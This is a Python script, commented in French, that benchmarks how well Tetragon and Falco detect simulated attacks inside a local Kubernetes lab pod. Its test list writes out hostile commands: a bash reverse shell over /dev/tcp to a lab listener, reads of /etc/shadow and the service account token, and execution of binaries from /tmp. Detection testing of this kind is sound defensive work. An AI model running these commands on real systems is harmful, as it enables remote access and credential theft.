#!/usr/bin/env python3
"""Taux de detection : rejoue 5 fois chaque attaque et chaque action normale,
puis compte les alertes de Tetragon (4 regles) et de Falco (regles par defaut).
Tout se passe dans le pod vuln-app du lab, sans connexion vers l'exterieur.

  python3 benchmarks/scripts/detection-e2.py          rejoue tout (environ 8 minutes)
  python3 benchmarks/scripts/detection-e2.py relire   relit le dernier test sans rien rejouer
"""
import csv
import json
import os
import re
import shlex
import subprocess
import sys
import time
from datetime import datetime, timezone

CONTEXTE = "kind-ebpf-lab"
REPETITIONS = 5
PAUSE = 6          # secondes entre deux actions
ATTENTE_FIN = 45   # les alertes arrivent parfois en retard sur WSL2
SHADOW = "/etc/shadow"
TOKEN = "/var/run/secrets/kubernetes.io/serviceaccount/token"
R1, R2, R3, R4 = ("detect-shell-interactif", "detect-lecture-fichiers-sensibles",
                  "detect-reverse-shell", "detect-execution-tmp")
JOURNAL = os.path.expanduser("~/detection.log")
BRUT = "/tmp/detection-e2-tetragon.json"
F1 = "A shell was spawned in a container with an attached terminal"
F2 = "Sensitive file opened for reading by non-trusted program"
F3 = "Redirect stdout/stdin to network connection"
F4 = "Executing binary not part of base image"
# nom, nature, commande dans le conteneur, regle Tetragon, detail attendu, alerte Falco
TESTS = [
    ("1 shell interactif", "attaque", "id; hostname", R1, "/bin/bash", F1),
    ("2 lecture /etc/shadow", "attaque", f"cat {SHADOW} > /dev/null; true", R2, SHADOW, F2),
    ("2 lecture token", "attaque", f"cat {TOKEN} > /dev/null; true", R2, TOKEN, F2),
    ("3 reverse shell", "attaque", "timeout 3 bash -c 'bash -i >& /dev/tcp/@IP@/4444 0>&1'; true",
     R3, "4444", F3),
    ("4 programme dans /tmp", "attaque",
     "cp /bin/ls /tmp/@N@; chmod +x /tmp/@N@; /tmp/@N@ > /dev/null; rm -f /tmp/@N@", R4, "/tmp/", F4),
    ("4 fichier texte /tmp", "attaque",
     "echo '<p>test</p>' > /tmp/@N@; chmod +x /tmp/@N@; /tmp/@N@; rm -f /tmp/@N@", R4, "/tmp/", F4),
    ("1 depannage admin", "normal", "ps aux; df -h; true", R1, "/bin/bash", F1),
    ("2 fichiers anodins", "normal", "cat /etc/hostname /etc/resolv.conf; true", R2, "", F2),
    ("3 connexion DNS", "normal",
     "python3 -c \"import socket; socket.create_connection(('10.96.0.10', 53), 3)\"", R3, "", F3),
    ("4 script installation", "normal",
     "printf '#!/bin/sh\\necho ok\\n' > /tmp/@N@; chmod +x /tmp/@N@; /tmp/@N@; rm -f /tmp/@N@",
     R4, "/tmp/", F4),
]


def k(*args, essais=3, timeout=120):
    err = ""
    for i in range(essais):
        try:
            p = subprocess.run(["kubectl", "--context", CONTEXTE, *args],
                               capture_output=True, text=True, timeout=timeout)
            if p.returncode == 0:
                return p.stdout
            err = p.stderr.strip()
        except subprocess.TimeoutExpired:
            err = "delai depasse"
        if i + 1 < essais:
            time.sleep(5)
    raise RuntimeError(f"kubectl {' '.join(args[:6])} -> {err}")


def preparer():
    presentes = {p["metadata"]["name"] for p in json.loads(
        k("-n", "demo", "get", "tracingpolicynamespaced", "-o", "json"))["items"]}
    if not {R1, R2, R3, R4} <= presentes:
        sys.exit(f"STOP : il manque des regles Tetragon : {sorted({R1, R2, R3, R4} - presentes)}")
    k("-n", "kube-system", "rollout", "status", "ds/tetragon", "--timeout=100s")
    k("-n", "falco", "rollout", "status", "ds/falco", "--timeout=100s")
    k("-n", "demo", "rollout", "status", "deploy/vuln-app", "--timeout=100s")
    pods = json.loads(k("-n", "kube-system", "get", "pods", "-l", "app.kubernetes.io/name=tetragon",
                        "-o", "json"))["items"]
    tpod = [p["metadata"]["name"] for p in pods if p["spec"].get("nodeName") == "ebpf-lab-worker"]
    if not tpod:
        sys.exit("STOP : pas de pod Tetragon sur ebpf-lab-worker")
    k("-n", "demo", "delete", "pod", "listener-e2", "--ignore-not-found")
    k("-n", "demo", "run", "listener-e2", "--image=busybox", "--restart=Never", "--",
      "sh", "-c", "while true; do nc -l -p 4444; done")
    k("-n", "demo", "wait", "--for=condition=Ready", "pod/listener-e2", "--timeout=100s")
    ip = json.loads(k("-n", "demo", "get", "pod", "listener-e2", "-o", "json"))["status"]["podIP"]
    return tpod[0], ip


def jouer(commande):
    """Execute la commande dans vuln-app avec un vrai terminal, comme a la main."""
    cmd = shlex.join(["kubectl", "--context", CONTEXTE, "-n", "demo", "exec", "-it",
                      "deploy/vuln-app", "--", "/bin/bash", "-c", commande])
    p = subprocess.run(["script", "-qec", cmd, "/dev/null"], stdin=subprocess.DEVNULL,
                       capture_output=True, text=True, timeout=60)
    return p.returncode, p.stdout[-200:].strip()


def instant(texte):
    """2026-12-30T20:00:00.123456789Z -> secondes"""
    m = re.match(r"(\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d)(\.\d+)?", texte)
    t = datetime.strptime(m.group(1), "%Y-%m-%dT%H:%M:%S").replace(tzinfo=timezone.utc)
    return t.timestamp() + float(m.group(2) or 0)


def alertes_tetragon(chemin):
    res = []
    with open(chemin, errors="replace") as f:
        for ligne in f:
            try:
                e = json.loads(ligne)
            except ValueError:
                continue
            pk = e.get("process_kprobe")
            # pas de filtre sur le nom du pod : il manque parfois juste apres un redemarrage,
            # et les regles ne surveillent deja que le namespace demo
            if pk and pk.get("policy_name"):
                heure = e.get("time") or pk.get("process", {}).get("start_time")
                if heure:
                    res.append((instant(heure), pk["policy_name"], json.dumps(pk.get("args", ""))))
    return res


def alertes_falco(debut):
    depuis = datetime.fromtimestamp(debut - 5, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    noms = [p["metadata"]["name"] for p in json.loads(k("-n", "falco", "get", "pods", "-o", "json"))["items"]]
    res = []
    for nom in noms:
        for ligne in k("-n", "falco", "logs", nom, "-c", "falco", "--timestamps",
                       f"--since-time={depuis}").splitlines():
            m = re.match(r"(\S+Z) .*?(\d\d):(\d\d):(\d\d\.\d+)\D", ligne)
            if not m:
                continue
            ecrit = instant(m.group(1))
            minuit = ecrit - ecrit % 86400
            evt = minuit + int(m.group(2)) * 3600 + int(m.group(3)) * 60 + float(m.group(4))
            # l'heure affichee n'a pas de fuseau : on corrige le decalage en heures entieres
            evt += round((ecrit - evt) / 3600) * 3600
            res.append((evt, ligne))
    return res


DETAIL_FALCO = {F1: "", F2: SHADOW, F3: "4444", F4: "/tmp/essai"}


def bilan(faits):
    """faits : liste de (repetition, numero du test, debut, fin, note)"""
    ici = os.path.dirname(os.path.abspath(__file__))
    sortie = os.path.join(ici, "..", "results")
    os.makedirs(sortie, exist_ok=True)
    tetra, falco = alertes_tetragon(BRUT), alertes_falco(faits[0][2])
    lignes = []
    for rep, i, debut, fin, note in faits:
        nom, nature, _c, regle, detail, alerte = TESTS[i]
        t = any(debut <= x[0] < fin and x[1] == regle and detail in x[2] for x in tetra)
        a = [x[1] for x in falco if debut <= x[0] < fin and alerte in x[1]
             and DETAIL_FALCO[alerte] in x[1]]
        lignes.append({"repetition": rep, "test": nom, "nature": nature, "tetragon": int(t),
                       "falco": int(bool(a)), "falco_avec_nom_du_pod": int(any("vuln-app" in x for x in a)),
                       "note": note})
    with open(os.path.join(sortie, "detection-e2.csv"), "w", newline="") as fic:
        w = csv.DictWriter(fic, lignes[0].keys())
        w.writeheader()
        w.writerows(lignes)
    out = [f"Alertes recues sur {REPETITIONS} repetitions"]
    for nature, titre in (("attaque", "ATTAQUES (il faut une alerte)"),
                          ("normal", "ACTIONS NORMALES (une alerte = fausse alerte)")):
        out.append(f"\n{titre}\n{'':<26}{'Tetragon':>10}{'Falco':>10}{'dont pod nomme':>17}")
        for nom, nat, *_ in TESTS:
            if nat == nature:
                g = [l for l in lignes if l["test"] == nom]
                out.append(f"{nom:<26}{sum(l['tetragon'] for l in g):>8}/{len(g)}"
                           f"{sum(l['falco'] for l in g):>8}/{len(g)}"
                           f"{sum(l['falco_avec_nom_du_pod'] for l in g):>15}/{len(g)}")
    out.append(f"\n(controle : {len(tetra)} alertes Tetragon et {len(falco)} alertes Falco lues)")
    texte = "\n".join(out) + "\n"
    print("\n" + texte)
    with open(os.path.join(sortie, "detection-e2-resume.txt"), "w") as fic:
        fic.write(texte)


def relire():
    """Retrouve l'heure de chaque action dans ~/detection.log (heure de fin d'action)."""
    jour = time.strftime("%Y-%m-%d", time.localtime(os.path.getmtime(BRUT)))
    numeros = {t[0]: i for i, t in enumerate(TESTS)}
    fins = []
    for ligne in open(JOURNAL, errors="replace"):
        m = re.match(r"\[(\d\d:\d\d:\d\d)\] (\d+)/\d+ (.+)", ligne)
        if m:
            nom = max((n for n in numeros if m.group(3).startswith(n)), key=len)
            t = time.mktime(time.strptime(f"{jour} {m.group(1)}", "%Y-%m-%d %H:%M:%S"))
            fins.append((int(m.group(2)), numeros[nom], t, m.group(3)[len(nom):].strip()))
    if len(fins) != REPETITIONS * len(TESTS):
        sys.exit(f"ERREUR : {len(fins)} actions dans {JOURNAL} au lieu de {REPETITIONS * len(TESTS)}")
    # une action commence au moins 6 s (PAUSE) apres la fin de la precedente
    marge = PAUSE - 2
    faits = [(rep, i, fins[n - 1][2] + marge if n else fin - 10, fin + marge, note)
             for n, (rep, i, fin, note) in enumerate(fins)]
    bilan(faits)


def main():
    tpod, ip = preparer()
    flux = open(BRUT, "w")
    ecoute = subprocess.Popen(["kubectl", "--context", CONTEXTE, "-n", "kube-system", "exec", tpod,
                               "-c", "tetragon", "--", "tetra", "getevents", "-o", "json"],
                              stdout=flux, stderr=subprocess.DEVNULL)
    faits = []
    try:
        time.sleep(8)
        for rep in range(1, REPETITIONS + 1):
            for i, (nom, nature, cmd, *_r) in enumerate(TESTS):
                c = cmd.replace("@IP@", ip).replace("@N@", f"essai_{rep}_{i}")
                t0 = time.time()
                code, texte = jouer(c)
                note = "" if code == 0 else f"code {code} : {texte}"
                faits.append({"rep": rep, "i": i, "debut": t0, "note": note})
                print(f"[{time.strftime('%H:%M:%S')}] {rep}/{REPETITIONS} {nom} {note}", flush=True)
                time.sleep(PAUSE)
        print("J'attends les dernieres alertes...", flush=True)
        time.sleep(ATTENTE_FIN)
        coupe = ecoute.poll() is not None
    finally:
        ecoute.terminate()
        flux.close()
        try:
            k("-n", "demo", "delete", "pod", "listener-e2", "--ignore-not-found")
        except RuntimeError as e:
            print(f"listener-e2 non supprime : {e}")
    if coupe:
        sys.exit("ERREUR : l'ecoute Tetragon s'est coupee pendant le test. Relance la commande.")
    bilan([(f["rep"], f["i"], f["debut"],
            faits[n + 1]["debut"] if n + 1 < len(faits) else f["debut"] + 60, f["note"])
           for n, f in enumerate(faits)])


if __name__ == "__main__":
    try:
        relire() if sys.argv[1:] == ["relire"] else main()
    except RuntimeError as e:
        sys.exit(f"ERREUR : {e}")
